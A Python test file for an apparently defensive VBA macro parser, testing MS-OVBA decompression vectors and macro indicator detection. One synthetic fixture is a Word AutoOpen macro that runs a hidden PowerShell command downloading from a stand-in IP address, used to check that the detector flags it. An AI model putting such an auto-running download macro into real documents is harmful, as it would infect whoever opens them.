"""VBA (MS-OVBA) decompression and project reading. Decompression vectors: the MS-OVBA section 3.2 examples as reproduced in the test suite of
the open-source MS-OVBA-Compression project (github.com/Beakerboy/MS-OVBA-Compression, tests/test_decompressor.py and test_compressor.py);
the specification site itself was not reachable from the build environment. Projects are SYNTHETIC (tests/fixtures/cfbfix.py)."""
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[1] / "fixtures"), str(Path(__file__).resolve().parents[2] / "packages" / "core")]
import cfbfix as C  # noqa: E402
from argus_core.engine.parsers import ovba as O  # noqa: E402
from argus_core.engine.parsers.cfb import CFB  # noqa: E402

NORMAL = bytes.fromhex("012FB000236161616263646582660070616768696A013808616B6C00306D6E6F700671027004107273747576107778797A003C")
NONE = bytes.fromhex("0119B000616263646566676800696A6B6C6D6E6F700071727374757 62E".replace(" ", ""))
MAXIMUM = bytes.fromhex("0103B002614500")


class Decompress(unittest.TestCase):
    def test_published_vectors(self):
        self.assertEqual(O.decompress(NORMAL), b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa")
        self.assertEqual(O.decompress(NONE), b"abcdefghijklmnopqrstuv.")
        self.assertEqual(O.decompress(MAXIMUM), b"a" * 73)                  # one literal, then one copy token of length 72 at offset 1
        self.assertEqual(C.vba_compress(b"abcdefghijklmnopqrstuv."), NONE)  # the fixture writer produces the published bytes

    def test_round_trip_and_refusals(self):
        big = bytes(range(256)) * 50
        self.assertEqual(O.decompress(C.vba_compress(big)), big)
        for bad in (b"", b"\x02" + NONE[1:], NONE[:2], b"\x01\x2f\x80" + NORMAL[3:], b"\x01\x03\xb0\x01\x45\x00"):
            with self.assertRaises(ValueError):
                O.decompress(bad)
        with self.assertRaises(ValueError):
            O.decompress(MAXIMUM, max_out=10)


class Project(unittest.TestCase):
    SRC = ('Attribute VB_Name = "NewMacros"\r\nSub AutoOpen()\r\n  CreateObject("WScript.Shell").Run "powershell -w hidden -c iwr http://198.51.100.7/a"\r\n'
           'End Sub\r\n')

    def test_word_and_excel_layouts(self):
        for prefix in ("Macros", "_VBA_PROJECT_CUR"):
            c = CFB(C.build([("WordDocument", b"\0" * 10)] + C.vba_project([("NewMacros", self.SRC), ("ThisDocument", 'Attribute VB_Name = "ThisDocument"\r\n')],
                                                                             prefix=prefix)))
            self.assertEqual(O.find_vba(c), [f"{prefix}/VBA"])
            p = O.read_project(c, f"{prefix}/VBA")
            self.assertEqual(p["errors"], [])
            m = {x["name"]: x for x in p["modules"]}
            self.assertEqual(m["NewMacros"]["autoexec"], ["autoopen"])
            self.assertEqual(sorted(m["NewMacros"]["indicators"]), ["powershell", "script_object", "shell", "url"])
            self.assertEqual(m["NewMacros"]["indicators"]["url"], ["http://198.51.100.7"])
            self.assertEqual((m["ThisDocument"]["code_lines"], m["ThisDocument"]["autoexec"], m["ThisDocument"]["indicators"]), (0, [], {}))

    def test_bad_module_offset_is_reported(self):
        st = C.vba_project([("M", "Sub A()\r\nEnd Sub\r\n")], cache=b"")
        st = [(n, b if not n.endswith("/M") else b"\x00" * 3) for n, b in st]
        p = O.read_project(CFB(C.build(st)), "Macros/VBA")
        self.assertEqual(p["modules"], [])
        self.assertTrue(p["errors"])


if __name__ == "__main__":
    unittest.main()
